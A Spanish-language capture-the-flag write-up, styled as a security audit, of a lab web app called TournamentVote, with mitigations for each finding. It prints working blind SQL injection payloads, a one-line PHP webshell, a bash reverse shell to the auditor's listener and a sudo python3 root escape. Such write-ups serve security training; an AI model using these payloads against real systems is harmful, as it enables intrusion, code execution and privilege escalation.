# Auditoría de seguridad — GGEZ

**Objetivo:** `172.17.0.2`  
**Alcance:** auditoría externa blackbox, sin credenciales iniciales y sin acceso previo al servidor.  
**Fecha:** 16–17 de diciembre de 2026  
**Autor:** chifay  
**Resultado:** compromiso completo del sistema hasta `root` y obtención de la flag `GGez{██████████████████████████}`.

---

## Resumen ejecutivo

La aplicación web **TournamentVote** expone un flujo de registro y votación para elegir al campeón de un torneo. La auditoría identificó una inyección SQL ciega en `signup.php`, una lógica de votación fácilmente automatizable y la exposición de un servicio FTP anónimo cuando un candidato supera los 1000 votos.

La cadena de explotación permitió:

1. Extraer información de la base de datos mediante SQLi ciega.
2. Automatizar el registro de cuentas y emitir más de 1000 votos.
3. Acceder por FTP anónimo y subir un archivo PHP ejecutable desde la web.
4. Obtener ejecución remota de comandos como `www-data`.
5. Leer credenciales en el historial de bash de `www-data`.
6. Escalar a `n3onbyte` y, mediante una regla `sudo` insegura, a `root`.
7. Leer la flag en `/root/flag.txt`.

La flag fue validada en el panel del laboratorio, que confirmó el compromiso con el mensaje **¡Conquistado!**.

---

## Cadena de explotación

```text
Reconocimiento (80/tcp)
        │
        ▼
Enumeración web (TournamentVote: index.php, signup.php, vote.php)
        │
        ▼
SQLi ciega en signup.php (username) → esquema y datos de la BD
        │
        ▼
Registro masivo + votación automatizada → 1005 votos (> 1000)
        │
        ▼
Apertura de FTP 21 (vsftpd 3.0.3)
        │
        ▼
Login anónimo + subida de winner_script.php a /files
        │
        ▼
Ejecución web vía /winner_script.php?cmd=... → RCE como www-data
        │
        ▼
Reverse shell hacia 172.17.0.1:4444
        │
        ▼
Lectura de /var/www/.bash_history → n3onbyte:[REDACTADO]
        │
        ▼
su n3onbyte → sudo -l: (ALL) NOPASSWD: /usr/bin/python3
        │
        ▼
sudo /usr/bin/python3 → root → /root/flag.txt
```

---

## 1. Reconocimiento

Se realizó un escaneo completo de puertos TCP y detección de versiones sobre el objetivo:

```bash
nmap -Pn -p- --min-rate 5000 172.17.0.2
```

Resultado: únicamente el puerto **80/tcp** se encontraba abierto, sirviendo HTTP.

![Reconocimiento inicial con nmap](evidencias/01-recon-nmap.png)

**Observación:** la superficie de ataque inicial se limita a la aplicación web. No había SSH, base de datos expuesta ni otros servicios accesibles.

---

## 2. Enumeración web

La inspección de cabeceras y contenido mostró:

- Servidor: `Apache/2.4.66 (Debian)`.
- Aplicación: **TournamentVote 🎮**, con un ranking de tres jugadores:
  - `xXShadowXx` — 0 votos
  - `N3onByte` — 0 votos
  - `PixelKing` — 0 votos
- Formulario de registro (`signup.php`) y flujo de votación (`vote.php`).

```bash
curl -si http://172.17.0.2/ | head -n 5
curl -s http://172.17.0.2/ | grep -E '<title>|<h1>|<td class="votes">'
```

Mediante fuzzing de directorios y extensiones con `ffuf` se localizaron los siguientes recursos:

```bash
ffuf -u http://172.17.0.2/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
  -e .php -mc 200,302 -t 100 -s | sort -u
```

Resultado:

- `index.php`
- `signup.php`
- `vote.php`
- `waf.php`

![Cabeceras, contenido y fuzzing web](evidencias/02-enumeracion-web.png)

`waf.php` respondió con código 200 pero sin contenido visible; no se observó que bloqueara las pruebas posteriores. El flujo de la aplicación permitía registrarse libremente y emitir un voto por cuenta.

---

## 3. Inyección SQL ciega en `signup.php`

### Detección

El formulario de registro comprueba si el nombre de usuario ya existe. Al enviar el parámetro `username` con una condición siempre verdadera, la respuesta mostró el mensaje `ya existe`:

```bash
curl -s --data-urlencode "username=' OR 1=1 -- -" \
     --data-urlencode "password=x" \
     http://172.17.0.2/signup.php | grep -o "ya existe"
```

Para confirmar la ejecución de SQL y la naturaleza ciega de la inyección se utilizó una prueba temporal:

```bash
time curl -s -o /dev/null \
  --data-urlencode "username=' OR SLEEP(2) -- -" \
  --data-urlencode "password=x" \
  http://172.17.0.2/signup.php
```

La respuesta tardó aproximadamente **2,079 segundos**, lo que confirma la ejecución de la condición `SLEEP(2)` en el motor de base de datos.

### Extracción de datos

Se implementó un extractor que utiliza el mensaje `ya existe` como oráculo booleano:

- Payload: `' OR (<condición>) -- -`
- Respuesta verdadera: contiene `ya existe`.
- Extracción carácter a carácter mediante búsqueda binaria sobre `LENGTH`, `SUBSTRING` y `ASCII`.

```bash
python3 scripts/sqli_blind.py
```

Datos extraídos:

| Dato | Valor |
|---|---|
| Base de datos | `tournamentvote` |
| Versión | `10.5.29-MariaDB-0+deb11u1` |
| Tablas | `users`, `players` |
| Columnas de `users` | `id`, `username`, `password`, `voted` |
| Columnas de `players` | `id`, `username`, `slogan`, `votes` |
| Contenido de `players` | `xXShadowXx:0, N3onByte:0, PixelKing:0` |

![Pruebas de SQLi ciega y extracción de información](evidencias/03-sqli-blind.png)

**Impacto:** un atacante no autenticado puede extraer información arbitraria de la base de datos (esquema, versión y datos de la aplicación) y, según los privilegios del usuario de base de datos, podría llegar a modificar o destruir información.

**Evidencia adicional:** la tabla `users` incluye una columna `voted`, lo que sugiere un control de voto único por cuenta; sin embargo, el registro de cuentas no está restringido, lo que permite crear tantas cuentas como sean necesarias.

---

## 4. Abuso de la lógica de votación

El flujo de votación utiliza:

- Una sesión PHP (`PHPSESSID`) tras el registro.
- Un token CSRF `_csrf` en el formulario.
- Un nombre de campo dinámico con formato `f<hex>` para las opciones de voto.

El token CSRF y el nombre del campo pueden obtenerse automáticamente de `vote.php`. No se observaron controles como CAPTCHA, verificación de correo electrónico, límite de peticiones por IP ni restricciones en la creación de cuentas.

Se automatizó el siguiente flujo por cada voto:

1. Registrar una cuenta aleatoria en `signup.php`.
2. Iniciar sesión con la cookie de sesión obtenida.
3. Solicitar `vote.php` y extraer `_csrf` y el campo dinámico.
4. Enviar el voto por el candidato objetivo.

```bash
python3 scripts/mass_vote.py xXShadowXx 1005
```

El script comprueba periódicamente el puerto 21. La salida mostró el avance hasta alcanzar el umbral:

```text
[+] 1000/1005 votos emitidos=1000 | FTP 21: ABIERTO
[!] Umbral superado: servicio FTP habilitado en 172.17.0.2:21
```

Al consultar el ranking, el candidato `xXShadowXx` aparecía con **1005 votos** en primera posición:

```bash
curl -s http://172.17.0.2/index.php | grep -B1 -A2 xXShadowXx
```

![Automatización de votos y apertura de FTP](evidencias/04-automatizacion-votos.png)

**Impacto:** la lógica de negocio puede ser manipulada para alterar el resultado del torneo y, además, provocar la apertura automática de un servicio FTP privilegiado. La confianza en un contador de votos no verificado para habilitar servicios de red constituye un problema de diseño de seguridad.

---

## 5. FTP anónimo y carga de webshell

Con el puerto 21 habilitado se confirmó el servicio y su versión:

```bash
nmap -Pn -sV -p21 172.17.0.2
```

Resultado:

```text
21/tcp open  ftp     vsftpd 3.0.3
```

La conexión permitió autenticación anónima:

```text
220 (vsFTPd 3.0.3)
331 Please specify the password.
230 Login successful.
```

El listado de la raíz del FTP mostró el directorio `files`, con permisos de escritura para el usuario del servicio FTP:

```text
dr-xr-xr-x    1 0        0            4096 Mar 18  2026 .
dr-xr-xr-x    1 0        0            4096 Mar 18  2026 ..
drwxr-xr-x    1 102      102          4096 Dec 17 13:46 files
```

Se subió un archivo PHP de 31 bytes con el contenido:

```php
<?php system($_GET['cmd']); ?>
```

El archivo se transfirió correctamente al directorio `/files` con el nombre `winner_script.php`:

```text
250 Directory successfully changed.
local: /tmp/winner_script.php remote: winner_script.php
226 Transfer complete.
```

![FTP anónimo, listado y carga de la webshell](evidencias/05-ftp-anonimo.png)

**Impacto:** el acceso anónimo con escritura en un directorio servido por la aplicación web permite a cualquier atacante depositar contenido arbitrario en el servidor.

---

## 6. Ejecución remota de comandos como `www-data`

El archivo subido se sirve y ejecuta desde la raíz web en `http://172.17.0.2/winner_script.php`. Se comprobó la ejecución de comandos:

```bash
curl -s "http://172.17.0.2/winner_script.php?cmd=id"
```

Resultado:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

También se ejecutó un comando compuesto para obtener información del entorno:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
ggez
Linux ggez 7.2.15+kali-amd64 #1 SMP PREEMPT_DYNAMIC Kali 7.2.15-1kali1 (2026-11-03) x86_64 GNU/Linux
/srv/ftp/files
```

![Ejecución de comandos como www-data](evidencias/06-webshell-wwwdata.png)

**Impacto:** ejecución remota de comandos arbitrarios en el servidor con los privilegios del usuario del servidor web (`www-data`). El directorio de trabajo del proceso web era `/srv/ftp/files`, por lo que el contenido subido por FTP quedaba directamente expuesto a la ejecución de PHP.

---

## 7. Reverse shell y post-explotación inicial

Para obtener una shell interactiva se levantó un listener en el host de auditoría, accesible desde el contenedor en la dirección `172.17.0.1`:

```bash
nc -lvnp 4444
```

Desde la webshell se lanzó una reverse shell con bash:

```bash
curl -s -G "http://172.17.0.2/winner_script.php" \
  --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/172.17.0.1/4444 0>&1'" &
```

La conexión entrante se estableció desde `172.17.0.2:56064` hacia `172.17.0.1:4444`. Tras confirmar con `id` que la shell se ejecutaba como `www-data`, se mejoró la TTY:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

![Reverse shell y confirmación de usuario www-data](evidencias/07-reverse-shell.png)

---

## 8. Credenciales en el historial de bash

Enumerando el sistema como `www-data` se localizó el archivo `/var/www/.bash_history`, legible y propiedad de `www-data`:

```bash
ls -la /var/www/.bash_history
cat /var/www/.bash_history
```

Contenido:

```text
ls /var/www/html
cat /var/www/html/index.php
su n3onbyte
[REDACTADO]
whoami
exit
```

El historial contenía la combinación de usuario y contraseña `n3onbyte:[REDACTADO]` en texto claro.

Además, `sudo -l` como `www-data` reveló una regla que permite iniciar el servicio FTP sin contraseña:

```text
User www-data may run the following commands on ggez:
    (ALL) NOPASSWD: /usr/sbin/service vsftpd start
```

![Credenciales en el historial y regla sudo de www-data](evidencias/08-credenciales-ocultas.png)

**Impacto:** exposición de credenciales de una cuenta interactiva del sistema, lo que permite pivotar desde el usuario del servicio web hacia un usuario con mayores privilegios. La existencia de la regla `sudo` para iniciar `vsftpd` también evidencia un privilegio innecesario concedido al usuario web.

---

## 9. Escalada a `n3onbyte`

Con las credenciales obtenidas se cambió de usuario:

```bash
su n3onbyte
# Contraseña: [REDACTADO]
id
sudo -l
```

Resultado:

```text
uid=1000(n3onbyte) gid=1000(n3onbyte) groups=1000(n3onbyte)

User n3onbyte may run the following commands on ggez:
    (ALL) NOPASSWD: /usr/bin/python3
```

![Cambio a n3onbyte y regla sudo con python3](evidencias/09-escalada-n3onbyte.png)

La regla `NOPASSWD` sobre `/usr/bin/python3` permite ejecutar código Python arbitrario como `root`, ya que el intérprete puede invocar `os.execl()` para lanzar una shell sin restricciones (técnica clásica de escape de `sudo` mediante intérpretes).

---

## 10. Escalada final a `root` y captura de la flag

Se explotó la regla `sudo` de `n3onbyte`:

```bash
sudo /usr/bin/python3 -c 'import os; os.execl("/bin/bash","bash")'
```

La shell resultante tenía `uid=0(root)`. Se accedió al directorio `/root` y se leyó la flag:

```bash
id
cd /root && pwd && ls -la
cat flag.txt
```

Resultado:

```text
uid=0(root) gid=0(root) groups=0(root)

-rw------- 1 root root   33 Mar 18  2026 flag.txt
GGez{██████████████████████████}
```

![Acceso root y lectura de la flag](evidencias/10-root-flag.png)

---

## 11. Validación de la flag

La flag se introdujo en el panel de control del laboratorio, que confirmó la finalización del reto:

```text
➤ Flag: GGez{██████████████████████████}

🎉 ¡Conquistado!
Completado:   2026-12-17 07:47:51 -0600
```

![Validación de la flag en el laboratorio](evidencias/11-flag-validada.png)

---

## Hallazgos y mitigaciones

| ID | Hallazgo | Severidad | Componente afectado |
|---|---|---|---|
| F1 | Inyección SQL ciega | Alta | `signup.php` — parámetro `username` |
| F2 | Lógica de votación manipulable | Alta | Registro y votación (`signup.php`, `vote.php`) |
| F3 | FTP anónimo con escritura | Crítica | `vsftpd 3.0.3`, directorio `/files` |
| F4 | Carga y ejecución de webshell | Crítica | Apache/PHP y directorio FTP expuesto |
| F5 | Credenciales en historial de bash | Alta | `/var/www/.bash_history` |
| F6 | Escalada vía `sudo` con `python3` | Crítica | `sudoers` de `n3onbyte` |
| F7 | Regla `sudo` innecesaria para `www-data` | Media | `sudoers` de `www-data` |
| F8 | Apertura automática de FTP por votos | Alta | Lógica de aplicación y exposición de servicios |

### F1 — Inyección SQL ciega en `signup.php`

**Descripción:** el parámetro `username` se inserta en una consulta SQL sin parametrizar. Aunque la aplicación no muestra errores ni resultados directos, el mensaje `ya existe` actúa como oráculo booleano y permite extraer información mediante condiciones condicionales y retardos de tiempo.

**Mitigación:**

- Utilizar consultas preparadas con parámetros vinculados (`PDO`/`mysqli`) en todas las operaciones con base de datos.
- Validar el formato y longitud del nombre de usuario con una lista blanca de caracteres permitidos.
- No construir consultas mediante concatenación de cadenas.
- Aplicar el principio de mínimo privilegio al usuario de base de datos de la aplicación.
- Implementar límites de tasa y monitorización de patrones anómalos en los parámetros de entrada.
- Evitar mensajes de respuesta que permitan distinguir condiciones SQL verdaderas y falsas.

### F2 — Automatización del registro y la votación

**Descripción:** el sistema permite crear cuentas de forma ilimitada y emitir un voto por cuenta sin verificación de identidad, CAPTCHA ni límites de velocidad. Esto permite inflar los votos de cualquier candidato.

**Mitigación:**

- Verificar la identidad del votante (correo electrónico, teléfono o proveedor de identidad) y limitar a un voto por identidad verificada.
- Implementar controles anti-bot (CAPTCHA, análisis de comportamiento y reputación de IP).
- Aplicar límites de tasa por IP, sesión y cuenta.
- Auditar y monitorizar picos anómalos de registros y votos.
- No confiar en el contador de votos para desencadenar acciones privilegiadas.

### F3 — FTP anónimo con permisos de escritura

**Descripción:** `vsftpd 3.0.3` permite autenticación anónima y el directorio `/files` es escribible por el usuario anónimo.

**Mitigación:**

- Deshabilitar el acceso anónimo (`anonymous_enable=NO`).
- Sustituir FTP por SFTP/FTPS autenticado con cuentas individuales.
- Aislar el servicio FTP en un contenedor o host separado sin relación con el código web.
- Aplicar el principio de mínimo privilegio al usuario del servicio FTP.
- No montar directorios de carga dentro de la raíz web.

### F4 — Ejecución de archivos subidos

**Descripción:** el archivo `winner_script.php` subido por FTP se sirve y ejecuta desde la raíz web, lo que convierte la escritura FTP en ejecución remota de comandos.

**Mitigación:**

- Deshabilitar la ejecución de PHP en directorios de carga (`php_admin_flag engine off`).
- Almacenar los archivos subidos fuera de la raíz web y servirlos mediante un script controlado.
- Validar tipo MIME, extensión y contenido; renombrar los archivos en el servidor.
- Impedir la carga de extensiones ejecutables (`.php`, `.phtml`, `.phar`, etc.).
- Configurar el sistema de archivos de carga con `noexec`, `nosuid` y `nodev`.
- Monitorizar la aparición de archivos nuevos en directorios servidos por el servidor web.

### F5 — Credenciales expuestas en `/var/www/.bash_history`

**Descripción:** el historial de bash del usuario `www-data` contiene la contraseña de `n3onbyte` en texto claro.

**Mitigación:**

- Eliminar los historiales de los usuarios de servicio y no almacenar credenciales en comandos interactivos.
- Deshabilitar la shell interactiva para cuentas de servicio (`/usr/sbin/nologin`).
- Restringir los permisos de los directorios personales y de los archivos de historial.
- Rotar inmediatamente la contraseña de `n3onbyte` y cualquier otra credencial potencialmente reutilizada.
- Utilizar gestores de secretos y autenticación centralizada en lugar de credenciales locales compartidas.
- Evitar `su` entre cuentas de servicio y usar cuentas administrativas dedicadas con trazabilidad.

### F6 — Escalada de privilegios mediante `sudo python3`

**Descripción:** `n3onbyte` puede ejecutar `/usr/bin/python3` como `root` sin contraseña. Al tratarse de un intérprete de propósito general, permite ejecutar comandos arbitrarios y obtener una shell root.

**Mitigación:**

- Eliminar la regla `NOPASSWD` sobre `/usr/bin/python3`.
- No permitir intérpretes ni binarios con capacidad de escape en `sudoers` (`python`, `perl`, `bash`, `find`, `awk`, `vim`, etc.).
- Si se necesita una tarea administrativa concreta, crear un script propiedad de `root` con permisos restringidos que realice únicamente esa tarea y autorizarlo explícitamente.
- Auditar periódicamente las reglas de `sudoers` con `visudo -c` y revisar `sudo -l` para todas las cuentas.

### F7 — Regla `sudo` concedida a `www-data`

**Descripción:** `www-data` puede ejecutar `sudo /usr/sbin/service vsftpd start` sin contraseña. Aunque la regla parece limitada, concede al usuario del servidor web la capacidad de iniciar un servicio del sistema y evidencia un privilegio innecesario.

**Mitigación:**

- Eliminar la regla de `sudoers` para `www-data`.
- Gestionar el ciclo de vida de los servicios desde cuentas administrativas dedicadas o mediante herramientas de orquestación.
- Si la aplicación necesita notificar un evento, hacerlo mediante una API interna autenticada y no otorgando privilegios de `sudo` al usuario web.

### F8 — Apertura automática de FTP condicionada por votos

**Descripción:** superar los 1000 votos provoca la apertura del servicio FTP. Un atacante puede manipular la lógica de votación para exponer un servicio que debería permanecer inactivo o inaccesible.

**Mitigación:**

- Desacoplar la lógica de negocio del despliegue de servicios de red.
- No habilitar servicios privilegiados de forma automática a partir de datos controlados por usuarios.
- Requerir autenticación y autorización administrativa para cualquier cambio de exposición de servicios.
- Segmentar la red y aplicar listas de control de acceso por defecto.

---

## Indicadores de compromiso y artefactos

- **Webshell:** `/srv/ftp/files/winner_script.php` (31 bytes, `<?php system($_GET['cmd']); ?>`).
- **URL de ejecución:** `http://172.17.0.2/winner_script.php?cmd=...`.
- **Conexión reversa:** `172.17.0.2:56064 → 172.17.0.1:4444` (TCP).
- **Cuentas creadas:** cuentas `fan_*` generadas de forma masiva por el script de votación.
- **Registro alterado:** candidato `xXShadowXx` con 1005 votos.
- **Archivo sensible:** `/var/www/.bash_history` con credenciales de `n3onbyte`.
- **Flag:** `/root/flag.txt` → `GGez{██████████████████████████}`.

### Scripts utilizados

- `scripts/sqli_blind.py`: extracción mediante SQLi ciega y oráculo booleano.
- `scripts/mass_vote.py`: registro y votación automatizados.
- `scripts/winner_script.php`: webshell PHP subida por FTP.

---

## Conclusión

El sistema pudo comprometerse por completo partiendo de un único servicio HTTP expuesto. La combinación de una inyección SQL ciega, una lógica de votación sin controles anti-abuso y la apertura automática de un FTP anónimo con escritura en un directorio ejecutable permitió pasar de un acceso no autenticado a la ejecución de comandos como `www-data`.

Posteriormente, la exposición de credenciales en el historial de bash y una regla `sudo` insegura sobre `/usr/bin/python3` permitieron escalar hasta `root`. Las correcciones deben priorizar la eliminación del FTP anónimo y de la ejecución de archivos subidos, la parametrización de consultas SQL, la protección del flujo de votación y la revisión completa de las reglas `sudo` y de los secretos almacenados en el servidor.
